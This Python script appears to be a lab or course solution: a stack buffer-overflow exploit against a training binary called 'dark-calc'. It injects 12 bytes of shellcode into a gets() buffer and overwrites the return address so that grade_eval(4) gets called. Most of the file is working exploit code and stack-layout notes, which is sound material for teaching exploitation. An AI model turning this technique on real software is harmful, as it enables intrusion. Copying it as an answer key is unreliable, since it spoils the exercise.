#!/usr/bin/env python3
"""Task 2: run shellcode from the stack to call grade_eval(4) in dark-calc.

dark-calc maps its call stack at a fixed, executable address (see
init_fixed_stack: mmap(0x721000000000, ..., PROT_READ|WRITE|EXEC,
MAP_FIXED)).  So input()'s frame pointer is constant: rbp = 0x721000800fe0
and the gets() buffer expression[] starts at rbp - 0x10 = 0x721000800fd0.

The stack frame of input() is:

    [rbp-0x10 .. rbp-0x01]  expression[16]   <- shellcode goes here
    [rbp      .. rbp+0x07]  saved rbp
    [rbp+0x08 .. rbp+0x0f]  return address   <- point back to expression[0]

Shellcode (12 bytes, Intel syntax):

    bf 04 00 00 00     mov    edi, 0x4          ; grade = 4  (x86-64 arg1)
    b8 87 1a 40 00     mov    eax, 0x401a87     ; &grade_eval
    ff d0              call   rax               ; call grade_eval(4)

Using `call rax` (rather than push+ret) keeps rsp 16-byte aligned for the
printf() inside grade_eval, which glibc requires.
"""
import sys

grade_eval = 0x401A87

shellcode = (
    b"\xbf\x04\x00\x00\x00"   # mov edi, 4
    b"\xb8\x87\x1a\x40\x00"   # mov eax, grade_eval
    b"\xff\xd0"               # call rax
)
assert len(shellcode) == 12

# Fixed stack address of expression[] (rbp - 0x10).
expression_addr = 0x721000800FD0

payload = shellcode.ljust(16, b"\x90")   # fill expression[16]
payload += b"\x90" * 8                    # saved rbp (clobbered, unused)
payload += expression_addr.to_bytes(8, "little")  # ret -> shellcode

sys.stdout.buffer.write(payload)
